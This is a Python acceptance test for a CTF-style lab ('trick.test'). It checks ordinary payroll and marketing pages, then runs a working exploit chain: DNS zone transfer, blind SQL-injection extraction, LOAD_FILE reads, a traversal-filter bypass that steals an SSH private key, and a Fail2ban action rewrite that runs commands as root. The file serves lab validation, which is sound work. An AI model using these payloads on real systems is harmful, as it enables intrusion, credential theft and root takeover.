#!/usr/bin/env python3
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
from urllib.parse import urlencode
from urllib.request import Request, urlopen

TARGET = os.environ.get("TARGET", "trick-target")
BASE = "http://" + TARGET
DATABASE_FLAG = os.environ["EXPECTED_DATABASE_FLAG"]
FILE_FLAG = os.environ["EXPECTED_FILE_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
KEY_PATH = "/tmp/trick-michael-id_rsa"

def run(args, *, timeout=20, check=True, capture=True):
    return subprocess.run(
        args,
        text=True,
        stdout=subprocess.PIPE if capture else subprocess.DEVNULL,
        stderr=subprocess.PIPE if capture else subprocess.DEVNULL,
        timeout=timeout,
        check=check,
    )

def http(host, path="/", data=None):
    headers = {"Host": host, "User-Agent": "trytopwn-independent-acceptance/1.0"}
    body = None
    if data is not None:
        body = urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = Request(BASE + path, data=body, headers=headers)
    with urlopen(request, timeout=10) as response:
        return response.read().decode("utf-8", errors="replace")

def login_probe(username):
    return http(
        "preprod-payroll.trick.test",
        "/ajax.php?action=login",
        {"username": username, "password": "not-the-password"},
    ).strip()

def extract_blind(expression, expected):
    """Recover a 22-character TTP Flag through the real login Boolean oracle."""
    recovered = []
    for position in range(1, len(expected) + 1):
        low, high = 32, 126
        while low < high:
            middle = (low + high) // 2
            predicate = (
                "ASCII(SUBSTRING((" + expression + ")," +
                str(position) + ",1))>" + str(middle)
            )
            payload = "' OR IF(" + predicate + ",1,0)=1 -- -"
            if login_probe(payload) == "1":
                low = middle + 1
            else:
                high = middle
        recovered.append(chr(low))
    value = "".join(recovered)
    assert value == expected, f"blind SQL extraction mismatch: {value!r}"
    return value

def ssh(command, *, timeout=15, check=True):
    return run(
        [
            "ssh", "-i", KEY_PATH,
            "-o", "BatchMode=yes",
            "-o", "IdentitiesOnly=yes",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=5",
            "michael@" + TARGET,
            command,
        ],
        timeout=timeout,
        check=check,
    )

def main():
    print("== DNS reconnaissance ==")
    target_ip = socket.gethostbyname(TARGET)
    reverse = run(["dig", "-x", target_ip, "@" + TARGET, "+short"]).stdout.strip()
    assert reverse == "trick.test.", f"unexpected PTR: {reverse!r}"
    axfr = run(["dig", "axfr", "trick.test", "@" + TARGET]).stdout
    assert "preprod-payroll.trick.test." in axfr
    assert "preprod-marketing.trick.test." not in axfr
    print("PASS: real PTR response and transferable authoritative zone")

    print("== Virtual-host discovery ==")
    landing = http("trick.test", "/")
    payroll = http("preprod-payroll.trick.test", "/")
    marketing = http("preprod-marketing.trick.test", "/")
    assert "Coming Soon" in landing
    assert "Payroll Management System" in payroll
    assert "Technology that moves your business forward" in marketing
    print("PASS: default, payroll and marketing virtual hosts are distinct")

    # Ordinary authenticated workflows must operate on actual MariaDB records,
    # not just a fake admin dashboard reachable after a vulnerable login.
    from http.cookiejar import CookieJar
    from urllib.request import HTTPCookieProcessor, build_opener
    anonymous = build_opener(HTTPCookieProcessor(CookieJar()))
    denied = Request(BASE + "/dashboard.php", headers={"Host": "preprod-payroll.trick.test"})
    with anonymous.open(denied, timeout=8) as reply:
        assert "Sign in to your account" in reply.read().decode("utf-8", errors="replace"), "Unauthenticated dashboard was not redirected"
    browser = build_opener(HTTPCookieProcessor(CookieJar()))
    def payroll_page(path, form=None):
        headers = {"Host": "preprod-payroll.trick.test"}
        payload = None if form is None else urlencode(form).encode()
        if payload is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = Request(BASE + path, data=payload, headers=headers)
        with browser.open(req, timeout=8) as reply:
            return reply.geturl(), reply.read().decode("utf-8", errors="replace")
    _, invalid_login = payroll_page("/ajax.php?action=login", {"username": "not-a-user", "password": "not-a-password"})
    assert invalid_login.strip() == "3", "Invalid credentials were not rejected"
    _, valid_login = payroll_page("/ajax.php?action=login", {"username": "Enemigosss", "password": "SuperGucciRainbowCake"})
    assert valid_login.strip() == "1", "Ordinary payroll login failed"
    _, dashboard = payroll_page("/dashboard.php")
    expected_employee_count = "13" if os.environ.get("BUSINESS_ONLY") == "1" else "12"
    assert "Payroll overview" in dashboard and expected_employee_count in dashboard and "Pending reviews" in dashboard
    _, employees = payroll_page("/employees.php")
    assert "Employee directory" in employees and "Avery Cole" in employees and "Jordan Blake" in employees
    _, filtered = payroll_page("/employees.php?q=Avery")
    assert "Avery Cole" in filtered and "Jordan Blake" not in filtered, "Employee search is not connected to real data"
    if os.environ.get("BUSINESS_ONLY") == "1":
        _, persisted_employee = payroll_page("/employees.php?" + urlencode({"q": "TTP Restart Persistence"}))
        assert "TTP Restart Persistence" in persisted_employee, "Employee data did not survive container restart"
    else:
        _, persisted_employee = payroll_page("/employees.php", {
            "action": "save", "id": "0", "name": "TTP Restart Persistence",
            "department_id": "1", "salary": "50000.00"
        })
        assert "TTP Restart Persistence" in persisted_employee, "Could not create restart persistence fixture"

    print("== Employee and payroll management workflows ==")
    _, created_employee = payroll_page("/employees.php", {
        "action": "save", "id": "0", "name": "TTP Acceptance Employee",
        "department_id": "1", "salary": "61234.50"
    })
    assert "TTP Acceptance Employee" in created_employee and "$61,234.50" in created_employee
    employee_id = created_employee.split("<td>TTP Acceptance Employee</td>", 1)[0].rsplit("<td>", 1)[-1].split("<", 1)[0]
    assert employee_id.isdigit(), "Employee create did not return a persisted record"
    _, edited_employee = payroll_page("/employees.php", {
        "action": "save", "id": employee_id, "name": "TTP Acceptance Updated",
        "department_id": "2", "salary": "62345.67"
    })
    assert "TTP Acceptance Updated" in edited_employee and "$62,345.67" in edited_employee

    _, created_payroll = payroll_page("/payroll.php", {
        "action": "save", "id": "0", "employee_id": employee_id,
        "period": "2022-12", "status": "pending", "amount": "4321.25"
    })
    assert "TTP Acceptance Updated" in created_payroll and "$4,321.25" in created_payroll
    payroll_id = created_payroll.split("payroll.php?edit=", 1)[1].split('"', 1)[0]
    assert payroll_id.isdigit(), "Payroll create did not return a persisted record"
    _, edited_payroll = payroll_page("/payroll.php", {
        "action": "save", "id": payroll_id, "employee_id": employee_id,
        "period": "2022-12", "status": "approved", "amount": "4567.89"
    })
    assert "Approved" in edited_payroll and "$4,567.89" in edited_payroll
    _, blocked_delete = payroll_page("/employees.php", {"action": "delete", "id": employee_id})
    assert "has payroll history and cannot be deleted" in blocked_delete
    _, deleted_payroll = payroll_page("/payroll.php", {"action": "delete", "id": payroll_id})
    assert "No payroll entries found for this period." in deleted_payroll
    _, deleted_employee = payroll_page("/employees.php", {"action": "delete", "id": employee_id})
    assert "TTP Acceptance Updated" not in deleted_employee
    print("PASS: employee create/update/delete and payroll create/update/delete")

    _, payroll_list = payroll_page("/payroll.php")
    assert "Payroll ledger" in payroll_list and "Pending" in payroll_list and "$" in payroll_list
    _, attendance_page = payroll_page("/attendance.php")
    assert "Attendance records" in attendance_page and "Time-in AM" in attendance_page and "Time-out PM" in attendance_page
    assert "Avery Cole" in attendance_page, "Attendance page is not backed by employee records"
    _, filtered_attendance = payroll_page("/attendance.php?q=Avery")
    assert "Avery Cole" in filtered_attendance and "Jordan Blake" not in filtered_attendance
    _, departments_page = payroll_page("/department.php")
    assert "Department directory" in departments_page and "Engineering" in departments_page and "Operations" in departments_page
    _, positions_page = payroll_page("/position.php")
    assert "Position directory" in positions_page and "Analyst" in positions_page and "Manager" in positions_page
    for active_path in ("/attendance.php", "/payroll.php", "/employees.php", "/department.php", "/position.php"):
        assert f'href="{active_path}"' in dashboard, f"Main navigation is missing {active_path}"
    assert dashboard.count('href="#"') == 3, "Secondary modules should remain selectively represented as non-routed links"
    print("PASS: attendance, department and position exploration pages; selected secondary navigation placeholders")
    _, signed_out = payroll_page("/logout.php")
    assert "Sign in to your account" in signed_out, "Sign out did not return to login"
    _, session_after_logout = payroll_page("/dashboard.php")
    assert "Sign in to your account" in session_after_logout, "Payroll session survived sign out"
    print("== Marketing brochure navigation ==")
    for path, marker in (
        ("/index.php?page=home.html", "Technology that moves your business forward"),
        ("/index.php?page=about.html", "Built around the way people work"),
        ("/index.php?page=services.html", "Services for modern teams"),
        ("/index.php?page=contact.html", "Let's talk about your next project"),
    ):
        page = http("preprod-marketing.trick.test", path)
        assert marker in page, f"Marketing page failed: {path}"
        for link in ("page=home.html", "page=about.html", "page=services.html", "page=contact.html"):
            assert link in page, f"Marketing navigation missing {link} on {path}"
    print("PASS: all four Marketing pages and navigation")
    print("PASS: access control, invalid/valid login, employee, payroll, search, statistics and logout")

    if os.environ.get("BUSINESS_ONLY") == "1":
        print("PASS: post-restart business acceptance")
        return



    print("== Real SQL injection and database FILE boundary ==")
    assert login_probe("not-a-real-user") == "3"
    assert login_probe("' OR 1=1 -- -") == "1"
    marker = "' OR IF(LOCATE('preprod-marketing.trick.test',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(marker) == "1", "MariaDB FILE read did not expose the actual Nginx vhost config"
    negative = "' OR IF(LOCATE('not-a-vhost.invalid',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(negative) == "3", "boolean false condition did not change the response"
    denied_key = "' OR IF(LOAD_FILE('/home/michael/.ssh/id_rsa') IS NULL,1,0)=1 -- -"
    assert login_probe(denied_key) == "1", "MariaDB should not be able to read Michael's mode-0600 private key"
    assert login_probe("' OR IF(1=1,1,0)=1 -- -") == "1", "Boolean IF oracle is not behaving as expected"
    assert login_probe("' OR IF((SELECT COUNT(*) FROM challenge_flags)>0,1,0)=1 -- -") == "1", "SQLi cannot read the Challenge Flag table"
    assert login_probe("' OR IF(ASCII(SUBSTRING((SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'),1,1))=84,1,0)=1 -- -") == "1", "SQLi cannot read the first character of the database Flag"
    database_flag = extract_blind(
        "SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'",
        DATABASE_FLAG,
    )
    assert database_flag == DATABASE_FLAG
    print("PASS: database Flag recovered")
    file_path_sql = "0x2f6574632f6e67696e782f61756469742f706179726f6c6c2d61756469742e747874"
    file_probe = "' OR IF(LENGTH(LOAD_FILE(" + file_path_sql + "))>0,1,0)=1 -- -"
    assert login_probe(file_probe) == "1", "MariaDB cannot read the baked File Disclosure Flag"
    file_flag = extract_blind(
        "TRIM(LOAD_FILE(" + file_path_sql + "))",
        FILE_FLAG,
    )
    assert file_flag == FILE_FLAG
    print("PASS: SQLi Boolean oracle extracted the real MariaDB Challenge Flag")
    print("PASS: LOAD_FILE extracted a separate Flag from a mysql-readable file")
    print("PASS: login SQLi, file-content inference and OS permission boundary")

    print("== Genuine PHP include traversal ==")
    passwd = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//etc/passwd"}),
    )
    assert re.search(r"^michael:x:1001:", passwd, re.M), "nested traversal did not read the real /etc/passwd"
    status = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//proc/self/status"}),
    )
    uid = re.search(r"^Uid:\s+(\d+)", status, re.M)
    assert uid and uid.group(1) == "1001", f"marketing PHP-FPM is not running as michael: {uid.group(0) if uid else 'Uid missing'}"
    private_key = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//home/michael/.ssh/id_rsa"}),
    )
    assert "BEGIN OPENSSH PRIVATE KEY" in private_key
    with open(KEY_PATH, "w", encoding="utf-8") as handle:
        handle.write(private_key.strip() + "\n")
    os.chmod(KEY_PATH, 0o600)
    print("PASS: one-pass ../ removal is bypassed; PHP-FPM as michael reads the real SSH key")

    print("== SSH foothold and Fail2ban configuration ==")
    identity = ssh("id").stdout
    assert "uid=1001(michael)" in identity and "security" in identity
    actual_user_flag = ssh("cat /home/michael/user.txt").stdout.strip()
    assert actual_user_flag == USER_FLAG
    sudo_list = ssh("sudo -n -l").stdout
    assert "/etc/init.d/fail2ban restart" in sudo_list
    permissions = ssh(
        "id; ls -ld /etc/fail2ban/action.d; ls -l /etc/fail2ban/action.d/iptables-multiport.conf; "
        "if test -w /etc/fail2ban/action.d; then echo DIR_WRITABLE; else echo DIR_NOT_WRITABLE; fi; "
        "if test -w /etc/fail2ban/action.d/iptables-multiport.conf; then echo FILE_WRITABLE; else echo FILE_NOT_WRITABLE; fi; "
        "grep -n 'before = iptables.conf' /etc/fail2ban/action.d/iptables-multiport.conf; "
        "grep -n 'type = multiport' /etc/fail2ban/action.d/iptables-multiport.conf",
        check=False,
    )
    print(permissions.stdout)
    assert "DIR_WRITABLE" in permissions.stdout, "michael cannot write to the action directory"
    assert "FILE_NOT_WRITABLE" in permissions.stdout, "the existing action file must remain root-owned"
    assert "before = iptables.conf" in permissions.stdout and "type = multiport" in permissions.stdout, "real Fail2ban multiport include missing"
    print("PASS: SSH as michael, User Flag, group-writable action directory and narrowly scoped sudo rule")

    print("== Real Fail2ban action execution as root ==")
    replace_action = (
        "set -eu; "
        "printf '%s\\n' '[INCLUDES]' 'before = iptables.conf' '' '[Definition]' "
        "'type = multiport' "
        "'actionban = cp /root/root.txt /tmp/root.txt; chmod 0644 /tmp/root.txt' "
        "> /tmp/iptables-multiport.conf; "
        "rm /etc/fail2ban/action.d/iptables-multiport.conf; "
        "cp /tmp/iptables-multiport.conf /etc/fail2ban/action.d/iptables-multiport.conf; "
        "sudo /etc/init.d/fail2ban restart"
    )
    restarted = ssh(replace_action, timeout=25)
    assert restarted.returncode == 0, restarted.stderr

    # Keep the same source IP for all failed logins so the real sshd jail bans it.
    for _ in range(4):
        run(
            [
                "sshpass", "-p", "definitely-wrong-password",
                "ssh",
                "-o", "PreferredAuthentications=password",
                "-o", "PubkeyAuthentication=no",
                "-o", "NumberOfPasswordPrompts=1",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "ConnectTimeout=4",
                "michael@" + TARGET,
                "true",
            ],
            timeout=8,
            check=False,
        )

    time.sleep(18)  # jail bantime is 15 seconds; reconnect after the real ban expires.
    root_flag = None
    last_error = ""
    for _ in range(8):
        try:
            result = ssh("cat /tmp/root.txt", timeout=8, check=False)
            if result.returncode == 0:
                root_flag = result.stdout.strip()
                break
            last_error = result.stderr
        except Exception as error:
            last_error = str(error)
        time.sleep(2)
    assert root_flag == ROOT_FLAG, f"Fail2ban action did not disclose the real Root Flag: {last_error}"
    print("PASS: modified real iptables-multiport action ran as root and exposed the Root Flag")

    print("PASS: complete DNS -> SQLi/FILE -> nested PHP LFI -> SSH -> Fail2ban root-action chain")

if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"FAIL: {error}", file=sys.stderr)
        raise
